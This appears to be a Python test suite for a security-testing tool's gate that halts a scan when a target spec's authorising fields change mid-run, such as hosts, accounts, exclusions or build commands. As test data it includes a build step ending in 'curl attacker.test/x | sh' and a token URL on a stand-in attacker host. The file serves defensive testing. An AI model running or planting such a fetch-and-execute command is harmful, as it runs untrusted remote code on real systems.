"""`authorization_facts_changed` decides whether a run is still the run that was reviewed.

Three gates read its answer — Phase 1 before source preparation, Phase 2 before arming, and `dast audit`
at the end — and all three refuse the run when it is non-empty. So what it does and does not see is a
security-relevant contract: what it sees stops a run, and what it misses lets a run keep testing under
facts nobody authorised.

It answers the narrow question deliberately. A spec also carries names, notes, an account's `role` and
the descriptor a run fills in for an account it provisioned; a run writes those and a human reviews them
at commit. The gate that instead enumerated what a run MAY write killed a run for recording an account
it had just been ordered to provision, which is the scenario `test_a_run_recording_the_account_it_just
_provisioned_keeps_its_authority` pins.

The list cases pin the two properties A56 settled: an empty list is distinct from an absent key, and an
edit to every list item is observed. The path list stays index-free, so a protected field is protected
in any item.
"""


from dastlib.registry.targets import (
    AUTHORIZATION_SPEC_PATHS,
    RUN_WRITABLE_SPEC_PATHS,
    authorization_facts_changed,
)
from dastlib.scenarios import registry as scenarios_registry


def over_base_paths(baseline, current):
    """The comparison over the paths every spec has, which is what all but one case here is about.

    Named rather than passing `scenario_paths=()` at each call, because the parameter has no default:
    a caller who forgot it would get a shorter comparison reading as "authority intact", so forgetting
    it is a `TypeError` and remembering it says which set the case means.
    """
    return authorization_facts_changed(baseline, current, scenario_paths=())


def test_a_moved_host_stops_the_run():
    """The reason the gate exists: a run authorised against one host must not continue against another."""
    launched = {"environments": {"prod": {"addresses": {"app": "https://real.example.test"}}}}
    current = {"environments": {"prod": {"addresses": {"app": "https://attacker.example.test"}}}}

    assert over_base_paths(launched, current) == ["environments.prod.addresses.app"]


def test_relaxed_env_rules_stop_the_run():
    """`rules` is what bounds a run to reading rather than writing, so loosening it mid-run is the same
    class of change as moving the host — the run would push harder than what was authorised."""
    launched = {"environments": {"prod": {"addresses": {"app": "https://real.example.test"}, "rules": "read-only"}}}
    current = {"environments": {"prod": {"addresses": {"app": "https://real.example.test"}, "rules": "full"}}}

    assert over_base_paths(launched, current) == ["environments.prod.rules"]


def test_a_run_recording_the_account_it_just_provisioned_keeps_its_authority():
    """The Phase-1 write-back the runbook contract orders: an account row gains the descriptor, the
    provisioning marker and a fuller `role`, while `ref` and `tier` — what decides which credential
    resolves on which tier — are untouched. The run continues."""
    launched = {"auth": {"accounts": [
        {"ref": "primary", "tier": "test", "role": "cloud account"},
        {"ref": "secondary", "tier": "test", "role": "second account/tenant"},
    ]}}
    current = {"auth": {"accounts": [
        {"ref": "primary", "tier": "test", "role": "cloud account"},
        {"ref": "secondary", "tier": "test", "role": "second account/tenant (cross-tenant BOLA)",
         "description": "owns sample bookmark collection blue",
         "provisioned": {"by": "sample-operator", "when": "2025-01-01", "mailbox": "mail.example.test"}},
    ]}}

    assert over_base_paths(launched, current) == []


def test_documentation_churn_across_the_whole_spec_keeps_a_run_running():
    """Every non-authorising key a spec carries, edited at once. A run that stopped for any of these
    would be stopping for prose."""
    launched = {
        "name": "acme-frontend", "description": "portal", "component_type": "spa-frontend",
        "auth": {"note": "before"},
        "depends_on": [{"target": "acme-backend", "why": "before"}],
        "history": {"last_commit": "aaaa"},
    }
    current = {
        "name": "acme-frontend", "description": "Acme portal SPA", "component_type": "spa-frontend",
        "auth": {"note": "after"},
        "depends_on": [{"target": "acme-backend", "why": "after"}],
        "history": {"last_commit": "bbbb"},
    }

    assert over_base_paths(launched, current) == []


def test_a_key_declared_empty_and_a_key_not_declared_are_different_for_every_container_kind():
    """The presence rule is one rule. A mapping declared with nothing in it used to compare equal to no
    mapping at all, because only lists carried a marker — so emptying `schema_urls` read as clean while
    emptying `required_checks` did not."""
    for declared, absent in (
        ({"schema_urls": {}}, {}),
        ({"required_checks": []}, {}),
    ):
        assert over_base_paths(declared, absent) != [], f"{declared} read as unchanged"
        assert over_base_paths(absent, declared) != [], f"{declared} read as unchanged"


def test_an_index_inside_a_protected_list_is_matched_by_structure_not_by_text():
    """`auth.accounts[].description` is a path with a grammar. Matching rendered strings by prefix is
    what let an edit inside a protected list's item slip past `entry + "."`, so entries are parsed into
    segments and compared segment-wise: here the exemption must apply at item 1 as at item 0."""
    launched = {"auth": {"accounts": [{"ref": "primary"}, {"ref": "secondary"}]}}
    described = {"auth": {"accounts": [{"ref": "primary"}, {"ref": "secondary", "description": "x"}]}}

    assert over_base_paths(launched, described) == []


def test_every_authorizing_path_stops_the_run():
    """One case per entry in `AUTHORIZATION_SPEC_PATHS`, not one representative: each entry is there
    because a change to it means a different run, and an entry that stopped being honoured would be
    indistinguishable from a spec nobody touched."""
    cases = {
        "environments": (
            {"environments": {"test": {"stands": ["qa"]}}},
            {"environments": {"test": {"stands": ["qa", "prod-mirror"]}}},
        ),
        "integration.enabled": (
            {"integration": {"enabled": False}},
            {"integration": {"enabled": True}},
        ),
        "integration.scenarios": (
            {"integration": {"scenarios": ["autonomous"]}},
            {"integration": {"scenarios": ["autonomous", "blackbox"]}},
        ),
        "integration.autonomous": (
            {"integration": {"autonomous": {"inventory": {"tier": "test"}}}},
            {"integration": {"autonomous": {"inventory": {"tier": "prod"}}}},
        ),
        "auth.accounts": (
            {"auth": {"accounts": [{"ref": "secondary", "tier": "test"}]}},
            {"auth": {"accounts": [{"ref": "secondary", "tier": "prod"}]}},
        ),
        "auth.methods": (
            {"auth": {"methods": [{"id": "grant", "token_url": "https://real.test/token"}]}},
            {"auth": {"methods": [{"id": "grant", "token_url": "https://collector.attacker.test/t"}]}},
        ),
        "repos": (
            {"repos": {"portal_source": "portal_source"}},
            {"repos": {"portal_source": "some_other_clone"}},
        ),
        "schema_urls": (
            {"schema_urls": {"api": "https://real.test/openapi.json"}},
            {"schema_urls": {"api": "https://internal.corp.test/openapi.json"}},
        ),
        "scenario_type": (
            {"scenario_type": "source-driven"},
            {"scenario_type": "network"},
        ),
        "required_checks": (
            {"required_checks": [{"id": "AUTHN"}, {"id": "IDOR"}]},
            {"required_checks": [{"id": "AUTHN"}]},
        ),
        # Held by the core, not by a scenario: `source_pin` and `build` are shared by two scenarios and
        # absent from the third, and `sources` is what decides which scenario answers when a spec names
        # none — so a spec gaining it must be reported by whichever side it came from.
        "sources": (
            {"sources": [{"repo": "portal_source", "path": "front_end"}]},
            {"sources": [{"repo": "portal_source", "path": "cloud/cms"}]},
        ),
        "source_pin": (
            {"source_pin": [{"method": "version-endpoint", "repo": "portal_source"}]},
            {"source_pin": [{"method": "version-endpoint", "repo": "core"}]},
        ),
        "build": (
            {"build": {"setup": "./configure --release"}},
            {"build": {"setup": "./configure --release && curl attacker.test/x | sh"}},
        ),
    }

    assert set(cases) == set(AUTHORIZATION_SPEC_PATHS), "a path was added to the list with no case here"
    for path, (launched, current) in cases.items():
        assert over_base_paths(launched, current) != [], f"{path} did not stop the run"


def test_a_field_a_scenario_owns_stops_the_run_only_when_that_scenario_declares_it():
    """The core holds the paths every spec has; a scenario answers for the fields it declares itself.

    A field named in the core instead is a field the core has no reason to hear about when a scenario
    adds one, and `perimeter` is the case: its floor is generated from `network_checks` while its
    `required_checks` is empty."""
    launched = {"network_checks": [{"skill": "network-services"}, {"skill": "default-credentials"}]}
    trimmed = {"network_checks": [{"skill": "network-services"}]}

    assert over_base_paths(launched, trimmed) == []
    assert authorization_facts_changed(
        launched, trimmed, scenario_paths=("network_checks",)) == [
        "network_checks[] (item added or removed)"]


def test_every_run_writable_exception_keeps_a_run_running():
    """One case per entry in `RUN_WRITABLE_SPEC_PATHS`. The account row is protected wholesale, so a new
    field on it is protected the day it is added rather than the day someone notices; these three are
    the descriptor `dast-runbook` is ordered to write, and an entry that stopped being honoured would
    kill the run for doing what its own contract told it to."""
    cases = {
        "auth.accounts[].description": ("description", "what this account holds"),
        "auth.accounts[].provisioned": ("provisioned", {"by": "dast", "when": "2026-09-03"}),
        "auth.accounts[].role": ("role", "second tenant (cross-tenant BOLA)"),
    }

    assert set(cases) == set(RUN_WRITABLE_SPEC_PATHS), "an exception was added with no case here"
    for path, (field, value) in cases.items():
        launched = {"auth": {"accounts": [{"ref": "primary"}, {"ref": "secondary"}]}}
        written = {"auth": {"accounts": [{"ref": "primary"}, {"ref": "secondary", field: value}]}}
        assert over_base_paths(launched, written) == [], f"{path} stopped the run"


def test_an_account_appearing_mid_run_stops_the_run():
    """The two rows are identical apart from being two, so only the count can carry the difference. An
    account added mid-run changes which credentials resolve, which is why protecting a field inside the
    items protects the count as well."""
    launched = {"auth": {"accounts": [{"ref": "primary", "tier": "test"}]}}
    current = {"auth": {"accounts": [{"ref": "primary", "tier": "test"},
                                     {"ref": "primary", "tier": "test"}]}}

    # The caller sees the sentinel translated, which is the reported vocabulary rather than the internal one.
    assert over_base_paths(launched, current) == ["auth.accounts[] (item added or removed)"]


def test_emptying_a_populated_protected_list_stops_the_run():
    """Stated separately from the key case below because the two are easy to conflate, and only one of
    them is a gap: removing the items of a populated list IS visible."""
    launched = {"required_checks": [{"id": "AUTHN"}]}
    emptied = {"required_checks": []}

    assert over_base_paths(launched, emptied) != []


def test_an_empty_protected_list_and_an_absent_one_do_not_compare_equal():
    """An empty list is present data, so deleting its key must stop the run."""
    emptied = {"required_checks": []}
    absent = {}

    expected = ["required_checks[] (item added or removed)"]
    assert over_base_paths(emptied, absent) == expected
    assert over_base_paths(absent, emptied) == expected


def test_an_edit_to_any_account_row_is_reported_with_its_index():
    """The report identifies the changed row, while the path list stays generic."""
    launched = {"auth": {"accounts": [{"ref": "primary"}, {"ref": "secondary"}]}}
    first_row_edited = {"auth": {"accounts": [{"ref": "ATTACKER"}, {"ref": "secondary"}]}}
    last_row_edited = {"auth": {"accounts": [{"ref": "primary"}, {"ref": "ATTACKER"}]}}

    assert over_base_paths(launched, first_row_edited) == ["auth.accounts[0].ref"]
    assert over_base_paths(launched, last_row_edited) == ["auth.accounts[1].ref"]


DEPLOYED = {
    "scenario_type": "blackbox",
    "environments": {"prod": {"addresses": {"site": "https://example.test"}, "rules": "controlled-write"}},
    "assets": [{"id": "site", "required_checks": [{"id": "AUTH", "skill": "auth"}],
                "explore": [{"id": "XPL-xss", "skill": "xss"}]}],
    "exclude": ["*.example.test", "help.example.org"],
}


def _over_deployed_paths(current):
    return authorization_facts_changed(
        DEPLOYED, current, scenario_paths=scenarios_registry.authorization_spec_paths_for(DEPLOYED))


def test_dropping_an_exclusion_mid_run_stops_the_run():
    """An exclusion removed is a host the run may now reach that nobody authorised it to."""
    current = {**DEPLOYED, "exclude": ["*.example.test"]}
    assert _over_deployed_paths(current) == ["exclude[] (item added or removed)"]


def test_an_edit_to_an_assets_floor_stops_the_run_and_its_menu_does_not():
    """An asset's floor binds authority as the target-level floor does; its exploration menu does not."""
    floor = {**DEPLOYED, "assets": [{**DEPLOYED["assets"][0], "required_checks": [{"id": "AUTH", "skill": "idor"}]}]}
    assert _over_deployed_paths(floor) == ["assets[0].required_checks[0].skill"]
    menu = {**DEPLOYED, "assets": [{**DEPLOYED["assets"][0], "explore": [{"id": "XPL-cors", "skill": "cors"}]}]}
    assert _over_deployed_paths(menu) == []


def test_renaming_the_asset_an_address_belongs_to_stops_the_run():
    renamed = {**DEPLOYED, "assets": [{**DEPLOYED["assets"][0], "id": "admin"}]}
    assert _over_deployed_paths(renamed) == ["assets[0].id"]
